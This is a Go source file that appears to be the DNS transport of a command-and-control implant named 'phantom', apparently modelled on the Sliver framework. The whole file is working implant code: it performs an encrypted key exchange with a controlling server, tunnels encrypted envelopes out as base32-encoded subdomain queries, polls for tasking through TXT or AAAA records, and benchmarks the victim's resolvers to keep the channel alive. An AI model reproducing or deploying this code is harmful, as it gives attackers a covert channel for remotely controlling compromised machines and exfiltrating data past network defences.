package dnsclient



import (
	"crypto/rand"
	"encoding/binary"
	"errors"
	"hash/crc32"
	"net"
	"net/url"
	"strconv"
	"strings"
	"sync"
	"time"

	"log"

	"github.com/cryptdefender3232/phantom/implant/phantom/cryptography"
	"github.com/cryptdefender3232/phantom/implant/phantom/encoders"
	"github.com/cryptdefender3232/phantom/implant/phantom/util"
	"github.com/cryptdefender3232/phantom/protobuf/dnspb"
	pb "github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"github.com/miekg/dns"
	"google.golang.org/protobuf/proto"
)

const (
	sessionIDBitMask = 0x00ffffff
	metricsMaxSize   = 8
	queueBufSize     = 1024
)

var (
	errMsgTooLong          = errors.New("{{if .Config.Debug}}Too much data to encode{{end}}")
	errInvalidDNSSessionID = errors.New("{{if .Config.Debug}}Invalid dns session id{{end}}")
	errNoResolvers         = errors.New("{{if .Config.Debug}}No resolvers found{{end}}")
	ErrTimeout             = errors.New("{{if .Config.Debug}}DNS Timeout{{end}}")
	ErrClosed              = errors.New("dns session closed")
	ErrInvalidResponse     = errors.New("invalid response")
	ErrInvalidIndex        = errors.New("invalid start/stop index")
	ErrEmptyResponse       = errors.New("empty response")
	ErrInvalidMsg          = errors.New("invalid dns message")
)

type DNSOptions struct {
	QueryTimeout       time.Duration
	RetryWait          time.Duration
	RetryCount         int
	MaxErrors          int
	WorkersPerResolver int
	NoTXT              bool
	ForceResolvConf    string
	ForceResolvers     string
}

func ParseDNSOptions(c2URI *url.URL) *DNSOptions {
	queryTimeout, err := time.ParseDuration(c2URI.Query().Get("timeout"))
	if err != nil {
		queryTimeout = time.Second * 5
	}
	retryWait, err := time.ParseDuration(c2URI.Query().Get("retry-wait"))
	if err != nil {
		retryWait = time.Second * 1
	}
	retryCount, err := strconv.Atoi(c2URI.Query().Get("retry-count"))
	if err != nil {
		retryCount = 3
	}
	workersPerResolver, err := strconv.Atoi(c2URI.Query().Get("workers-per-resolver"))
	if err != nil || workersPerResolver < 1 {
		workersPerResolver = 2
	}
	maxErrors, err := strconv.Atoi(c2URI.Query().Get("max-errors"))
	if err != nil || maxErrors < 0 {
		maxErrors = 10
	}

	return &DNSOptions{
		QueryTimeout:       queryTimeout,
		RetryWait:          retryWait,
		RetryCount:         retryCount,
		MaxErrors:          maxErrors,
		WorkersPerResolver: workersPerResolver,
		NoTXT:              strings.ToLower(c2URI.Query().Get("notxt")) == "true",
		ForceResolvConf:    c2URI.Query().Get("force-resolv-conf"),
		ForceResolvers:     c2URI.Query().Get("resolvers"),
	}
}

func DNSStartSession(parent string, opts *DNSOptions) (*PhantomDNSClient, error) {
	log.Printf("DNS client connecting to '%s' (timeout: %s) ...", parent, opts.QueryTimeout)
	client := NewDNSClient(parent, opts)
	err := client.SessionInit()
	if err != nil {
		return nil, err
	}
	return client, nil
}

func NewDNSClient(parent string, opts *DNSOptions) *PhantomDNSClient {
	parent = strings.TrimSuffix("."+strings.TrimPrefix(parent, "."), ".") + "."
	return &PhantomDNSClient{
		metadata:        map[string]*ResolverMetadata{},
		parent:          parent,
		noTXT:           opts.NoTXT,
		forceResolvConf: opts.ForceResolvConf,
		forceResolvers:  opts.ForceResolvers,
		queryTimeout:    opts.QueryTimeout,
		retryWait:       opts.RetryWait,
		retryCount:      opts.RetryCount,
		closed:          true,

		WorkersPerResolver: opts.WorkersPerResolver,
		subdataSpace:       254 - len(parent) - (1 + (254-len(parent))/64),
		base32:             encoders.Base32Encoder{},
	}
}

type PhantomDNSClient struct {
	resolvers  []DNSResolver
	resolvConf *dns.ClientConfig
	metadata   map[string]*ResolverMetadata

	parent          string
	retryWait       time.Duration
	retryCount      int
	queryTimeout    time.Duration
	noTXT           bool
	forceResolvConf string
	forceResolvers  string
	subdataSpace    int
	dnsSessionID    uint32
	msgCount        uint32
	closed          bool

	cipherCtx          *cryptography.CipherContext
	recvQueue          chan *DNSWork
	sendQueue          chan *DNSWork
	workerPool         []*DNSWorker
	WorkersPerResolver int

	base32 encoders.Base32Encoder
}

type DNSWork struct {
	QueryType uint16
	Domain    string
	Wg        *sync.WaitGroup
	Results   chan *DNSResult
}

type DNSResult struct {
	Data []byte
	Err  error
}

type DNSWorker struct {
	resolver DNSResolver
	Metadata *ResolverMetadata
	Ctrl     chan struct{}
}

func (w *DNSWorker) Start(id int, recvQueue <-chan *DNSWork, sendQueue <-chan *DNSWork) {
	go func() {
		log.Printf("[dns] starting worker #%d", id)

		for {
			var work *DNSWork
			select {
			case work = <-recvQueue:
			case work = <-sendQueue:
			case <-w.Ctrl:
				return
			}
			var data []byte
			var err error

			log.Printf("[dns] #%d work: %v", id, work)
			switch work.QueryType {
			case dns.TypeA:
				data, _, err = w.resolver.A(work.Domain)
			case dns.TypeAAAA:
				data, _, err = w.resolver.AAAA(work.Domain)
			case dns.TypeTXT:
				data, _, err = w.resolver.TXT(work.Domain)
			}
			if work.Results != nil {
				work.Results <- &DNSResult{data, err}
			}
			if work.Wg != nil {
				work.Wg.Done()
			}
		}
	}()
}

type ResolverMetadata struct {
	Address string
	Metrics []time.Duration
	Errors  int
}

func (s *PhantomDNSClient) SessionInit() error {
	err := s.loadResolvConf()
	if err != nil {
		return err
	}
	if len(s.resolvConf.Servers) < 1 {
		log.Printf("[dns] no configured resolvers!")
		return errNoResolvers
	}
	s.resolvers = []DNSResolver{}
	for _, server := range s.resolvConf.Servers {
		address, port := splitResolverAddress(server, s.resolvConf.Port)
		s.resolvers = append(s.resolvers,
			NewGenericResolver(address, port, s.retryWait, s.retryCount, s.queryTimeout, s.parent),
		)
	}
	log.Printf("[dns] found resolvers: %v", s.resolvConf.Servers)

	if s.dnsSessionID == 0 {
		sid, err := s.randomDNSSessionID()
		if err != nil {
			return err
		}
		s.dnsSessionID = sid
	}

	sKey := cryptography.RandomSymmetricKey()
	s.cipherCtx = cryptography.NewCipherContext(sKey)
	initData, err := cryptography.AgeKeyExToServer(sKey[:])
	if err != nil {
		log.Printf("[dns] failed to encrypt init msg %v", err)
		return err
	}
	initMsg := &dnspb.DNSMessage{
		ID:   s.nextMsgID(),
		Type: dnspb.DNSMessageType_INIT,
		Size: uint32(len(initData)),
	}

	var respData []byte
	var initErr error
	for _, resolver := range s.resolvers {
		respData, initErr = s.sendInit(resolver, s.base32, initMsg, initData)
		if initErr != nil {
			continue
		}
		if len(respData) < 1 {
			initErr = ErrEmptyResponse
			continue
		}
		data, err := s.cipherCtx.Decrypt(respData)
		if err != nil {
			initErr = err
			continue
		}
		if binary.LittleEndian.Uint32(data)&sessionIDBitMask != s.dnsSessionID {
			initErr = errInvalidDNSSessionID
			continue
		}
		initErr = nil
		break
	}
	if initErr != nil {
		log.Printf("[dns] init msg send failure %v", initErr)
		return initErr
	}

	log.Printf("[dns] key exchange was successful!")

	s.fingerprintResolvers()
	if len(s.resolvers) < 1 {
		log.Printf("[dns] no working resolvers!")
		return errNoResolvers
	}

	log.Printf("[dns] starting worker(s) ...")
	s.recvQueue = make(chan *DNSWork, queueBufSize)
	s.sendQueue = make(chan *DNSWork, queueBufSize)

	for i := 0; i < s.WorkersPerResolver; i++ {
		for id, resolver := range s.resolvers {
			worker := &DNSWorker{
				resolver: resolver,
				Metadata: s.metadata[resolver.Address()],
				Ctrl:     make(chan struct{}),
			}
			s.workerPool = append(s.workerPool, worker)
			worker.Start(id, s.recvQueue, s.sendQueue)
		}
	}

	s.closed = false
	return nil
}

func (s *PhantomDNSClient) sendInit(resolver DNSResolver, encoder encoders.Encoder, msg *dnspb.DNSMessage, data []byte) ([]byte, error) {
	allSubdata, err := s.SplitBuffer(msg, encoder, data)
	if err != nil {
		return nil, err
	}
	resp := []byte{}
	receivedResponse := false
	for index, subdata := range allSubdata {

		var respData []byte
		var err error
		if s.noTXT {
			respData, _, err = resolver.AAAA(subdata)
		} else {
			respData, _, err = resolver.TXT(subdata)
		}
		if err != nil {
			log.Printf("[dns] init msg failure %v", err)
			return nil, err
		}
		if 0 < len(respData) {
			if len(allSubdata) == 1 {
				resp = append(resp, respData...)
			} else {
				resp = respData
			}
			receivedResponse = true
		} else if len(allSubdata) == 1 || (index == len(allSubdata)-1 && !receivedResponse) {
			log.Printf("[dns] no data received in response")
			return nil, ErrInvalidResponse
		}
	}
	if !receivedResponse {
		log.Printf("[dns] no data received in response")
		return nil, ErrInvalidResponse
	}
	return resp, nil
}

func (s *PhantomDNSClient) WriteEnvelope(envelope *pb.Envelope) error {
	if s.closed {
		return ErrClosed
	}
	log.Printf("[dns] write envelope ...")

	envelopeData, err := proto.Marshal(envelope)
	if err != nil {
		return err
	}
	ciphertext, err := s.cipherCtx.Encrypt(envelopeData)
	if err != nil {
		return err
	}
	return s.parallelSend(ciphertext)
}

func (s *PhantomDNSClient) ReadEnvelope() (*pb.Envelope, error) {
	var respData []byte
	if s.closed {
		return nil, ErrClosed
	}
	log.Printf("[dns] read envelope ...")

	resolver, _ := s.randomResolver()
	pollMsg, err := s.pollMsg()
	if err != nil {
		return nil, err
	}
	domain, err := s.joinSubdataToParent(pollMsg)
	if err != nil {
		return nil, err
	}
	log.Printf("[dns] poll msg domain: %v", domain)

	if s.noTXT {
		respData, _, err = resolver.AAAA(domain)
		if err != nil {
			return nil, err
		}
	} else {
		respData, _, err = resolver.TXT(domain)
		if err != nil {
			return nil, err
		}
	}

	log.Printf("[dns] read msg resp data: %v", respData)
	if len(respData) < 1 {
		log.Printf("[dns] no data received in response")
		return nil, nil
	}

	dnsMsg := &dnspb.DNSMessage{}
	err = proto.Unmarshal(respData, dnsMsg)
	if err != nil {
		return nil, err
	}
	if dnsMsg.Type != dnspb.DNSMessageType_MANIFEST {
		return nil, ErrInvalidResponse
	}
	if dnsMsg.Size == 0 {
		return nil, nil
	}
	ciphertext, err := s.parallelRecv(dnsMsg)
	if err != nil {
		return nil, err
	}

	if len(respData) < 1 {
		log.Printf("[dns] no data received in message")
		return nil, nil
	}

	plaintext, err := s.cipherCtx.Decrypt(ciphertext)
	if err != nil && err != cryptography.ErrReplayAttack {
		return nil, err
	}

	clearMsg, err := s.clearMsg(dnsMsg.ID)
	if err != nil {
		return nil, err
	}
	domain, err = s.joinSubdataToParent(clearMsg)
	if err != nil {
		return nil, err
	}
	log.Printf("[dns] clear msg domain: %v", domain)

	respData, _, err = resolver.A(domain)
	if err != nil {
		log.Printf("[dns] clear msg error: %s", err)
	}

	envelope := &pb.Envelope{}
	err = proto.Unmarshal(plaintext, envelope)
	return envelope, err
}

func (s *PhantomDNSClient) CloseSession() error {
	s.closed = true
	for _, worker := range s.workerPool {
		worker.Ctrl <- struct{}{}
	}
	close(s.recvQueue)
	close(s.sendQueue)
	return nil
}

func (s *PhantomDNSClient) parallelSend(data []byte) error {
	msg := &dnspb.DNSMessage{
		Type: dnspb.DNSMessageType_DATA_FROM_IMPLANT,
		ID:   s.nextMsgID(),
		Size: uint32(len(data)),
	}

	domains, err := s.SplitBuffer(msg, s.base32, data)
	if err != nil {
		return err
	}

	wg := &sync.WaitGroup{}
	for _, domain := range domains {
		wg.Add(1)
		s.sendQueue <- &DNSWork{
			QueryType: dns.TypeA,
			Domain:    domain,
			Wg:        wg,
			Results:   nil,
		}
	}
	wg.Wait()
	return nil
}

func (s *PhantomDNSClient) parallelRecv(manifest *dnspb.DNSMessage) ([]byte, error) {
	if manifest.Type != dnspb.DNSMessageType_MANIFEST {
		return nil, ErrInvalidResponse
	}

	var bytesPerTxt uint32
	if s.noTXT {
		bytesPerTxt = 192
	} else {
		bytesPerTxt = 182
	}

	wg := &sync.WaitGroup{}
	results := make(chan *DNSResult, int(manifest.Size/bytesPerTxt)+1)
	for start := uint32(0); start < manifest.Size; start += bytesPerTxt {
		stop := start + bytesPerTxt
		if manifest.Size < stop {
			stop = manifest.Size
		}
		log.Printf("[dns] parallel read (%d): %d -> %d of %d", manifest.ID, start, stop, manifest.Size)
		recvMsg, _ := proto.Marshal(&dnspb.DNSMessage{
			ID:    manifest.ID,
			Type:  dnspb.DNSMessageType_DATA_TO_IMPLANT,
			Start: start,
			Stop:  stop,
		})
		encodedMsg, _ := s.base32.Encode(recvMsg)
		domain, err := s.joinSubdataToParent(string(encodedMsg))
		if err != nil {
			return nil, err
		}

		wg.Add(1)

		if s.noTXT {
			s.recvQueue <- &DNSWork{
				QueryType: dns.TypeAAAA,
				Domain:    domain,
				Wg:        wg,
				Results:   results,
			}
		} else {
			s.recvQueue <- &DNSWork{
				QueryType: dns.TypeTXT,
				Domain:    domain,
				Wg:        wg,
				Results:   results,
			}
		}
	}

	log.Printf("[dns] collecting read results ...")

	recvData := make(chan []byte)
	errors := []error{}
	go func() {
		log.Printf("[dns] Manifest Len: %d ", manifest.Size)
		recvDataBuf := make([]byte, manifest.Size)
		for result := range results {
			if result.Err != nil {
				errors = append(errors, result.Err)
				continue
			}
			log.Printf("[dns] read result data: Len: %d %v", len(result.Data), result.Data)
			recvMsg := &dnspb.DNSMessage{}
			err := proto.Unmarshal(result.Data, recvMsg)
			if err != nil {
				log.Printf("[dns] unmarshal error: %s", err)
				errors = append(errors, result.Err)
				continue
			}
			log.Printf("[dns] recv msg: %v", recvMsg)
			if manifest.Size < recvMsg.Start || int(manifest.Size) < int(recvMsg.Start)+len(recvMsg.Data) {
				log.Printf("[dns] invalid index")
				errors = append(errors, ErrInvalidIndex)
				continue
			}
			copy(recvDataBuf[recvMsg.Start:], recvMsg.Data)
		}
		log.Printf("[dns] all data collected: %v", recvDataBuf)
		recvData <- recvDataBuf
	}()

	log.Printf("[dns] waiting for workers ...")
	wg.Wait()

	log.Printf("[dns] workers completed, close results channel ...")
	close(results)

	if 0 < len(errors) {
		log.Printf("[dns] read errors: %v", errors)
		return nil, errors[0]
	}

	log.Printf("[dns] collecting recvData ...")
	return <-recvData, nil
}

func (s *PhantomDNSClient) SplitBuffer(msg *dnspb.DNSMessage, encoder encoders.Encoder, data []byte) ([]string, error) {
	subdata := []string{}
	start := 0
	stop := start
	lastLen := 0
	var encoded string
	encodedSubdata := []string{}
	for index := 0; stop < len(data); index++ {
		if len(data) < index {
			panic("boundary miscalculation")
		}
		msg.Start = uint32(start)
		if lastLen == 0 {
			stop += int(float64(s.subdataSpace)/2) - 1
		} else {
			stop += (lastLen - 4)
		}
		if len(data) <= stop {
			stop = len(data) - 1
		}

		encoded = ""
		for len(encoded) < (s.subdataSpace-1) && stop < len(data) {
			stop++
			msg.Data = data[start:stop]
			pbMsg, _ := proto.Marshal(msg)
			encodedValue, _ := encoder.Encode(pbMsg)
			encoded = string(encodedValue)
		}
		lastLen = len(msg.Data)
		encodedSubdata = append(encodedSubdata, encoded)
		domain, err := s.joinSubdataToParent(encoded)
		if err != nil {
			log.Printf("[dns] join subdata failed: %s", err)
			return nil, err
		}
		subdata = append(subdata, domain)
		start = stop
	}

	total := 0
	for _, domain := range encodedSubdata {
		dnsMsg := &dnspb.DNSMessage{}
		rawData, err := encoder.Decode([]byte(domain))
		if err != nil {
			log.Printf("[dns] decode failed: %s", err)
			panic("failed to decode subdata")
		}
		proto.Unmarshal(rawData, dnsMsg)
		total += len(dnsMsg.Data)
	}
	log.Printf("[dns] original data: %d bytes", len(data))
	log.Printf("[dns] total subdata: %d bytes", total)
	if total != len(data) {
		panic("failed to properly encode subdata")
	}

	return subdata, nil
}

func (s *PhantomDNSClient) randomDNSSessionID() (uint32, error) {
	randBuf := make([]byte, 4)
	for {
		_, err := rand.Read(randBuf)
		if err != nil {
			return 0, err
		}
		sid := binary.LittleEndian.Uint32(randBuf) & sessionIDBitMask
		if sid != 0 {
			return sid, nil
		}
	}
}

func (s *PhantomDNSClient) loadResolvConf() error {
	var err error
	if len(s.forceResolvConf) < 1 && s.forceResolvers == "" {
		s.resolvConf, err = dnsClientConfig()
	} else if s.forceResolvers != "" {
		resolversSlice := strings.Split(s.forceResolvers, " ")
		s.resolvConf, err = dns.ClientConfigFromReader(strings.NewReader("nameserver " + strings.Join(resolversSlice, "\nnameserver ")))
		if err != nil {
			log.Printf("[dns] Error trying to use specified resolvers (%s): %s", s.forceResolvers, err.Error())
		} else {
			log.Printf("[dns] Using specified DNS resolvers: %s", s.forceResolvers)
		}
	} else {
		s.resolvConf, err = dns.ClientConfigFromReader(strings.NewReader(s.forceResolvConf))
		if err != nil {
			log.Printf("[dns] Error trying to use forced resolv.conf (%s): %s", s.forceResolvConf, err.Error())
		} else {
			log.Printf("[dns] Using forced resolv.conf: %s", s.forceResolvConf)
		}
	}
	return err
}

func splitResolverAddress(server string, defaultPort string) (string, string) {
	server = strings.TrimSpace(server)
	if server == "" {
		return "", defaultPort
	}

	if host, port, err := net.SplitHostPort(server); err == nil {
		return host, port
	}
	if strings.HasPrefix(server, "[") && strings.HasSuffix(server, "]") {
		return strings.TrimSuffix(strings.TrimPrefix(server, "["), "]"), defaultPort
	}
	return server, defaultPort
}

func (s *PhantomDNSClient) joinSubdataToParent(subdata string) (string, error) {
	if s.subdataSpace < len(subdata) {
		return "", errMsgTooLong
	}
	subdomains := []string{}
	for index := 0; index < len(subdata); index += 63 {
		stop := index + 63
		if len(subdata) < stop {
			stop = len(subdata)
		}
		subdomains = append(subdomains, subdata[index:stop])
	}
	domain := strings.Join(subdomains, ".") + s.parent
	if 254 < len(domain) {
		return "", errMsgTooLong
	}
	return domain, nil
}

func (s *PhantomDNSClient) pollMsg() (string, error) {
	nonceBuf := make([]byte, 8)
	rand.Read(nonceBuf)
	pollMsg, _ := proto.Marshal(&dnspb.DNSMessage{
		ID:   s.dnsSessionID,
		Type: dnspb.DNSMessageType_POLL,
		Data: nonceBuf,
	})
	msg, _ := s.base32.Encode(pollMsg)
	return string(msg), nil
}

func (s *PhantomDNSClient) clearMsg(msgId uint32) (string, error) {
	nonceBuf := make([]byte, 8)
	rand.Read(nonceBuf)
	clearMsg, _ := proto.Marshal(&dnspb.DNSMessage{
		ID:   msgId,
		Type: dnspb.DNSMessageType_CLEAR,
		Data: nonceBuf,
	})
	msg, _ := s.base32.Encode(clearMsg)
	return string(msg), nil
}

func (s *PhantomDNSClient) fingerprintResolvers() {
	wg := &sync.WaitGroup{}
	log.Printf("[dns] Fingerprinting %d resolver(s) ...", len(s.resolvers))
	results := make(chan *ResolverMetadata)
	for id, resolver := range s.resolvers {
		wg.Add(1)
		go s.fingerprintResolver(id, wg, results, resolver)
	}
	done := make(chan struct{})
	go func() {
		for result := range results {
			s.metadata[result.Address] = result
		}
		done <- struct{}{}
	}()
	wg.Wait()
	close(results)
	<-done

	for _, result := range s.metadata {
		log.Printf("[dns] %s: avg rtt %s, errors %d",
			result.Address, s.averageRtt(result), result.Errors)
	}

	workingResolvers := []DNSResolver{}
	for _, resolver := range s.resolvers {
		meta := s.metadata[resolver.Address()]
		if 0 < meta.Errors {
			log.Printf("[dns] WARNING: removing resolver %s (too many errors)", resolver.Address())
			continue
		}
		workingResolvers = append(workingResolvers, resolver)
	}
	s.resolvers = workingResolvers
}

func (s *PhantomDNSClient) fingerprintResolver(id int, wg *sync.WaitGroup, results chan<- *ResolverMetadata, resolver DNSResolver) {
	defer wg.Done()
	meta := &ResolverMetadata{
		Address: resolver.Address(),
		Metrics: []time.Duration{},
		Errors:  0,
	}
	s.benchmark(id, resolver, meta)
	results <- meta
}

func (s *PhantomDNSClient) benchmark(id int, resolver DNSResolver, meta *ResolverMetadata) {
	for index := 0; index < metricsMaxSize/2; index++ {
		finger, fingerChecksum, err := s.fingerprintMsg(id)
		if err != nil {
			meta.Errors++
			log.Printf("[dns (%d)] failed to marshal fingerprint msg: %v", id, err)
			continue
		}
		encodedValue, _ := s.base32.Encode(finger)
		domain, err := s.joinSubdataToParent(string(encodedValue))
		if err != nil {
			meta.Errors++
			log.Printf("[dns (%d)] failed to encode subdata: %s", id, err)
			continue
		}
		data, rtt, err := resolver.A(domain)
		if err != nil || len(data) < 1 {
			meta.Errors++
			log.Printf("[dns (%d)] resolver failed: %s", id, err)
			continue
		}

		if fingerChecksum != binary.LittleEndian.Uint32(data) {
			meta.Errors++
			log.Printf("[dns (%d)] error checksum mismatch expected: %d, got: %d",
				id, fingerChecksum, binary.LittleEndian.Uint32(data))
			continue
		}
		s.recordMetrics(meta, rtt)
	}
}

func (s *PhantomDNSClient) fingerprintMsg(id int) ([]byte, uint32, error) {
	data := make([]byte, 8)
	rand.Read(data)
	fingerprintMsg := &dnspb.DNSMessage{
		Type: dnspb.DNSMessageType_NOP,
		ID:   s.msgID(uint32(id)),
		Data: data,
	}
	msg, err := proto.Marshal(fingerprintMsg)
	return msg, crc32.ChecksumIEEE(msg), err
}

func (s *PhantomDNSClient) msgID(id uint32) uint32 {
	return uint32(id<<24) | uint32(s.dnsSessionID)
}

func (s *PhantomDNSClient) nextMsgID() uint32 {
	s.msgCount++
	return s.msgID(s.msgCount % 255)
}

func (s *PhantomDNSClient) recordMetrics(meta *ResolverMetadata, rtt time.Duration) {
	if len(meta.Metrics) < metricsMaxSize {
		meta.Metrics = append([]time.Duration{rtt}, meta.Metrics...)
	} else {
		meta.Metrics = append([]time.Duration{rtt}, meta.Metrics[:metricsMaxSize-1]...)
	}
}

func (s *PhantomDNSClient) averageRtt(meta *ResolverMetadata) time.Duration {
	if len(meta.Metrics) < 1 {
		return time.Duration(0)
	}
	var sum time.Duration
	for _, rtt := range meta.Metrics {
		sum += rtt
	}
	return time.Duration(int64(sum) / int64(len(meta.Metrics)))
}

func (s *PhantomDNSClient) randomResolver() (DNSResolver, *ResolverMetadata) {
	resolver := s.resolvers[util.Intn(len(s.resolvers))]
	return resolver, s.metadata[resolver.Address()]
}

